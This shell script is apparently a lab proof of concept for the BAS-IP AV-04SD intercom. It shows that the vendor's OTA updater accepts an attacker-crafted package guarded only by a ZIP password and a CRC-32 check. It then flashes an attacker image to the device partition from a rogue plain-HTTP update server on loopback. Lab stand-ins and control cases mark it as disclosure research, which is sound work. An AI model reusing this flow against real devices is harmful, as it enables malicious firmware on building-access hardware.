#!/bin/sh
# Guest-side PoC steps for BAS-IP AV-04SD (B16-24), executed inside the emulated
# device through the lab shell:   sh /lab/guest_poc.sh <V|A|B|P|S|D>
#
# /lab holds the attacker-made OTA bundle (poc/craft_ota.py -> poc/good) and the
# vendor's own OTA package (control sample). The unmodified vendor updater
# /var/bin/bas_upd (the copy init.rc makes of /dnake/bin/bas_upd) is driven
# exactly the way the vendor web backend "desktop" drives it: cwd /dnake/data,
# LD_LIBRARY_PATH=/dnake/lib.
#
# Lab stand-ins (nothing in bas_upd is modified):
#   /dev/block/nande   -> virtio disk /dev/vda (64 MiB), a real block device
#                         standing in for the NAND partition bas_upd writes to
#   reboot             -> PATH shim that logs instead of rebooting the VM
#   127.0.0.1:8080     -> rogue update server (busybox httpd, guest loopback, plain HTTP)
export PATH=/tmp/shim:/var/bin:/dnake/bin:$PATH
export LD_LIBRARY_PATH=/dnake/lib:/system/lib
cd /dnake/data
IMGBYTES=16600000
nande_hash() { dd if=/dev/block/nande bs=$IMGBYTES count=1 2>/dev/null | sha256sum | cut -c1-64; }
nande_reset() { dd if=/dev/zero of=/dev/block/nande bs=1048576 count=16 2>/dev/null; }
log() { tr '\r' '\n' < /tmp/poc.out | grep -v "^$" | grep -v "Total\|Dload\|--:--"; }
stage() { mkdir -p /dnake/data/update; rm -f /dnake/data/update/*; }

setup() {
    [ -b /dev/block/nande ] || { nande_reset; ln -s /dev/vda /dev/block/nande; }
    mkdir -p /tmp/shim
    printf '#!/bin/sh\necho "[lab] reboot intercepted: $*"\n' > /tmp/shim/reboot
    chmod 755 /tmp/shim/reboot
    pidof httpd >/dev/null || { /bin/httpd -f -vv -p 127.0.0.1:8080 -h /lab > /tmp/poc-httpd.log 2>&1 & sleep 1; }
}

case "$1" in
V)  # control: the vendor's genuine OTA package -> passes "check"
    setup; stage
    cp /lab/vendor-ota.img /dnake/data/update/av-04sd-3.14.2-ota.img
    echo "== vendor package /lab/vendor-ota.img  $(sha256sum /lab/vendor-ota.img | cut -c1-64)"
    echo "== \$ cd /dnake/data && bas_upd check   (vendor's own package in /dnake/data/update)"
    bas_upd check > /tmp/poc.out 2>&1; echo "[rc=$?]"; log | tail -6
    ;;
A)  # "check" = the only verification step: ZIP password + CRC-32 -> attacker package passes
    setup; stage
    cp /lab/poc-ota.img /dnake/data/update/poc-ota.img
    echo "== attacker package /lab/poc-ota.img  $(sha256sum /lab/poc-ota.img | cut -c1-64) ($(stat -c %s /lab/poc-ota.img) bytes)"
    echo "== \$ cd /dnake/data && bas_upd check   (attacker package in /dnake/data/update)"
    bas_upd check > /tmp/poc.out 2>&1; echo "[rc=$?]"; log | tail -6
    ;;
B)  # one flipped ciphertext byte -> the only integrity check that exists fires
    setup; stage
    cp /lab/poc-ota.img /dnake/data/update/bad-ota.img
    printf '\101' | dd of=/dnake/data/update/bad-ota.img bs=1 seek=900000 conv=notrunc 2>/dev/null
    echo "== \$ bas_upd check   (same attacker package, 1 byte of the image member changed)"
    bas_upd check > /tmp/poc.out 2>&1; echo "[rc=$?]"; log | tail -6
    ;;
P)  # same package rebuilt with a different ZipCrypto password: rejected
    setup; stage
    cp /lab/poc-wrongpwd.img /dnake/data/update/poc-wrongpwd.img
    echo "== \$ bas_upd check   (package built with password 'not-the-vendor-password')"
    bas_upd check > /tmp/poc.out 2>&1; echo "[rc=$?]"; log | tail -6
    ;;
S)  # correct password + CRC but the name lacks the '.img' suffix: ignored by check
    setup; stage
    cp /lab/poc-ota.img /dnake/data/update/poc-ota.bin
    echo "== \$ bas_upd check   (attacker package named poc-ota.bin - no '.img' suffix)"
    bas_upd check > /tmp/poc.out 2>&1; echo "[rc=$?]"; log | tail -6
    ;;
D)  # full OTA flow against the rogue update server (plain HTTP, guest loopback)
    setup; stage
    nande_reset
    echo "== attacker image  /lab/ota.img      $(sha256sum /lab/ota.img | cut -c1-64)"
    echo "== attacker package /lab/poc-ota.img  $(sha256sum /lab/poc-ota.img | cut -c1-64) ($(stat -c %s /lab/poc-ota.img) bytes)"
    echo "== before: /dev/block/nande  $(nande_hash)"
    : > /tmp/poc-httpd.log
    echo "== \$ cd /dnake/data && bas_upd update http://127.0.0.1:8080/version.json"
    bas_upd update http://127.0.0.1:8080/version.json > /tmp/poc.out 2>&1; echo "[rc=$?]"; log | tail -14
    echo "== rogue update server log"; grep url /tmp/poc-httpd.log | tr -s ' '
    echo "== /dnake/data/update after the run:"; ls -l /dnake/data/update/
    echo "== after:  /dev/block/nande  $(nande_hash)"
    dd if=/dev/block/nande bs=$IMGBYTES count=1 2>/dev/null | cmp - /lab/ota.img && echo "== cmp: partition content IDENTICAL to attacker image"
    echo "== partition starts with:"; dd if=/dev/block/nande bs=110 count=1 2>/dev/null; echo
    ;;
*)  echo "usage: sh /lab/guest_poc.sh V|A|B|P|S|D";;
esac
